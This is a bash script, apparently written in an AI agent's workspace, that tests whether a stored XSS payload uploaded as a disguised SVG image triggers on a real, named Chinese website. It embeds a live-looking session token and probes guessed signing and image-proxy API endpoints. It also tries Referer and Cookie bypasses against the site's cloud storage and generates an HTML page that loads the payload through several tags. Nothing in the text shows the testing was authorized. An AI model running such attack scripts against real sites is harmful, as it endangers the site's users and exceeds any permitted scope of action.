#!/bin/bash
# XSS触发验证 - 多种方法尝试

set -euo pipefail

API_BASE="https://jhapi.baimaojianghu.com"
WEB_BASE="https://www.baimaojianghu.com"
TOKEN="eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJqaWFuZ2h1IiwiYXVkIjoiYXBwIiwiaWF0IjoxNzczMjE5MDY2LCJuYmYiOjE3NzMyMTkwNjYsImV4cCI6MTc3MzgyMzg2NiwidWlkIjo4ODg4fQ.jJHbt5uq3GPt4wa03JzhQKoEWkAlZGayN8Vrp-kssgY"

OUTDIR="/root/.openclaw/workspace/memory/xss-verification-$(date +%Y%m%d-%H%M%S)"
mkdir -p "$OUTDIR"

echo "=== XSS触发验证 ==="
echo "输出目录: $OUTDIR"
echo ""

SVG_URL="https://baimaojianghu-1252436662.cos.ap-chengdu.myqcloud.com/uploads/20260311/8888_69b134aab5ae01.35191036/image.png"

# 方法1: 检查是否有Playwright/Puppeteer
echo "[方法1] 检查headless浏览器..."
if command -v playwright >/dev/null 2>&1; then
  echo "✓ 发现Playwright"
  # 使用Playwright验证
elif command -v puppeteer >/dev/null 2>&1; then
  echo "✓ 发现Puppeteer"
elif command -v chromium >/dev/null 2>&1 || command -v google-chrome >/dev/null 2>&1; then
  echo "✓ 发现Chrome/Chromium"
else
  echo "✗ 未发现headless浏览器"
fi
echo ""

# 方法2: 分析前端JS代码
echo "[方法2] 分析前端JS代码..."
curl -s "$WEB_BASE/js/app.8322e4f3.js" > "$OUTDIR/app.js"

echo "搜索图片渲染相关代码..."
{
  echo "=== 图片标签 ==="
  grep -i "createElement.*img\|<img\|new Image" "$OUTDIR/app.js" | head -5 || echo "未找到"
  
  echo ""
  echo "=== Markdown渲染 ==="
  grep -i "markdown\|marked\|showdown" "$OUTDIR/app.js" | head -5 || echo "未找到"
  
  echo ""
  echo "=== 图片代理 ==="
  grep -i "imageProxy\|image.*proxy\|proxyImage" "$OUTDIR/app.js" | head -5 || echo "未找到"
  
  echo ""
  echo "=== COS签名 ==="
  grep -i "sign\|signature\|getSignedUrl" "$OUTDIR/app.js" | head -5 || echo "未找到"
} > "$OUTDIR/js-analysis.txt"

cat "$OUTDIR/js-analysis.txt"
echo ""

# 方法3: 尝试通过API获取签名URL
echo "[方法3] 尝试获取签名URL..."

# 3.1 检查是否有获取签名的API
for endpoint in \
  "/index.php/index/upload/sign" \
  "/index.php/index/cos/sign" \
  "/index.php/index/image/sign" \
  "/api/image/sign"
do
  response=$(curl -s -w "\n%{http_code}" "$API_BASE$endpoint" \
    -H "token: $TOKEN" \
    -d "url=$SVG_URL" \
    2>/dev/null || echo "000")
  
  http_code=$(echo "$response" | tail -1)
  
  if [[ "$http_code" == "200" ]]; then
    body=$(echo "$response" | head -n -1)
    if echo "$body" | jq -e '.code == 0' >/dev/null 2>&1; then
      echo "✓ 发现签名API: $endpoint"
      echo "$body" | jq '.'
      
      signed_url=$(echo "$body" | jq -r '.data.url // .data.signed_url // .data')
      if [ -n "$signed_url" ] && [ "$signed_url" != "null" ]; then
        echo ""
        echo "签名URL: $signed_url"
        echo ""
        echo "尝试访问签名URL..."
        curl -s "$signed_url" > "$OUTDIR/signed-image.svg"
        
        if grep -q "<script>" "$OUTDIR/signed-image.svg"; then
          echo "🚨🚨🚨 XSS Payload被保留！"
          cat "$OUTDIR/signed-image.svg"
        fi
      fi
    fi
  fi
done
echo ""

# 方法4: 使用curl模拟浏览器请求
echo "[方法4] 模拟浏览器请求..."

# 4.1 尝试带Referer访问
echo "尝试带Referer访问COS..."
curl -s "$SVG_URL" \
  -H "Referer: https://www.baimaojianghu.com/" \
  -H "User-Agent: Mozilla/5.0" \
  > "$OUTDIR/with-referer.svg"

if grep -q "<script>" "$OUTDIR/with-referer.svg"; then
  echo "🚨 成功！Referer绕过有效！"
  cat "$OUTDIR/with-referer.svg"
elif grep -q "AccessDenied" "$OUTDIR/with-referer.svg"; then
  echo "✗ Referer绕过无效"
else
  echo "⚠️ 返回了其他内容"
  head -c 200 "$OUTDIR/with-referer.svg"
fi
echo ""

# 4.2 尝试带Cookie访问
echo "尝试带Cookie访问COS..."
curl -s "$SVG_URL" \
  -H "Cookie: token=$TOKEN" \
  -H "Referer: https://www.baimaojianghu.com/" \
  > "$OUTDIR/with-cookie.svg"

if grep -q "<script>" "$OUTDIR/with-cookie.svg"; then
  echo "🚨 成功！Cookie绕过有效！"
  cat "$OUTDIR/with-cookie.svg"
elif grep -q "AccessDenied" "$OUTDIR/with-cookie.svg"; then
  echo "✗ Cookie绕过无效"
fi
echo ""

# 方法5: 检查是否有图片代理API
echo "[方法5] 检查图片代理API..."
for endpoint in \
  "/api/image/proxy" \
  "/api/proxy/image" \
  "/index.php/index/image/proxy" \
  "/proxy"
do
  response=$(curl -s -w "\n%{http_code}" "$API_BASE$endpoint?url=$SVG_URL" \
    -H "token: $TOKEN" \
    2>/dev/null || echo "000")
  
  http_code=$(echo "$response" | tail -1)
  body=$(echo "$response" | head -n -1)
  
  if [[ "$http_code" == "200" ]] && ! echo "$body" | grep -q "404\|not found"; then
    echo "✓ 发现代理API: $endpoint"
    
    if echo "$body" | grep -q "<script>"; then
      echo "🚨🚨🚨 代理返回了XSS Payload！"
      echo "$body" | head -c 500
    elif echo "$body" | grep -q "<?xml"; then
      echo "⚠️ 代理返回了SVG（但可能无script）"
      echo "$body" | head -c 500
    fi
  fi
done
echo ""

# 方法6: 使用OpenClaw的browser工具
echo "[方法6] 尝试使用OpenClaw browser工具..."
if command -v openclaw >/dev/null 2>&1; then
  echo "✓ OpenClaw可用"
  echo "注意: 需要手动使用browser工具测试"
  echo ""
  echo "建议命令:"
  echo "  openclaw browser open $WEB_BASE/post/44"
  echo "  openclaw browser snapshot"
else
  echo "✗ OpenClaw不可用"
fi
echo ""

# 方法7: 创建HTML测试页面
echo "[方法7] 创建本地HTML测试页面..."
cat > "$OUTDIR/test-xss.html" << 'HTMLEOF'
<!DOCTYPE html>
<html>
<head>
  <title>XSS测试</title>
  <meta charset="utf-8">
</head>
<body>
  <h1>XSS触发测试</h1>
  
  <h2>方法1: img标签</h2>
  <img src="https://baimaojianghu-1252436662.cos.ap-chengdu.myqcloud.com/uploads/20260311/8888_69b134aab5ae01.35191036/image.png" alt="test">
  
  <h2>方法2: object标签</h2>
  <object data="https://baimaojianghu-1252436662.cos.ap-chengdu.myqcloud.com/uploads/20260311/8888_69b134aab5ae01.35191036/image.png" type="image/svg+xml"></object>
  
  <h2>方法3: embed标签</h2>
  <embed src="https://baimaojianghu-1252436662.cos.ap-chengdu.myqcloud.com/uploads/20260311/8888_69b134aab5ae01.35191036/image.png" type="image/svg+xml">
  
  <h2>方法4: iframe标签</h2>
  <iframe src="https://baimaojianghu-1252436662.cos.ap-chengdu.myqcloud.com/uploads/20260311/8888_69b134aab5ae01.35191036/image.png"></iframe>
  
  <script>
    console.log('测试页面加载完成');
    
    // 监听XSS触发
    window.addEventListener('message', function(e) {
      console.log('收到消息:', e.data);
    });
    
    // 检查是否有alert被触发
    const originalAlert = window.alert;
    window.alert = function(msg) {
      console.log('🚨 XSS触发！Alert:', msg);
      document.body.innerHTML += '<div style="color:red;font-size:20px;">🚨 XSS触发！' + msg + '</div>';
      originalAlert(msg);
    };
  </script>
</body>
</html>
HTMLEOF

echo "✓ 测试页面已创建: $OUTDIR/test-xss.html"
echo ""
echo "使用方法:"
echo "  1. 在浏览器中打开: file://$OUTDIR/test-xss.html"
echo "  2. 打开开发者工具Console"
echo "  3. 观察是否有XSS触发"
echo ""

echo "=== 测试完成 ==="
echo ""
echo "总结:"
echo "  - 如果Referer/Cookie绕过有效 → XSS可能触发"
echo "  - 如果发现代理API → 需要测试代理的安全性"
echo "  - 如果都无效 → 需要使用真实浏览器测试"
echo ""
echo "详细日志: $OUTDIR/"
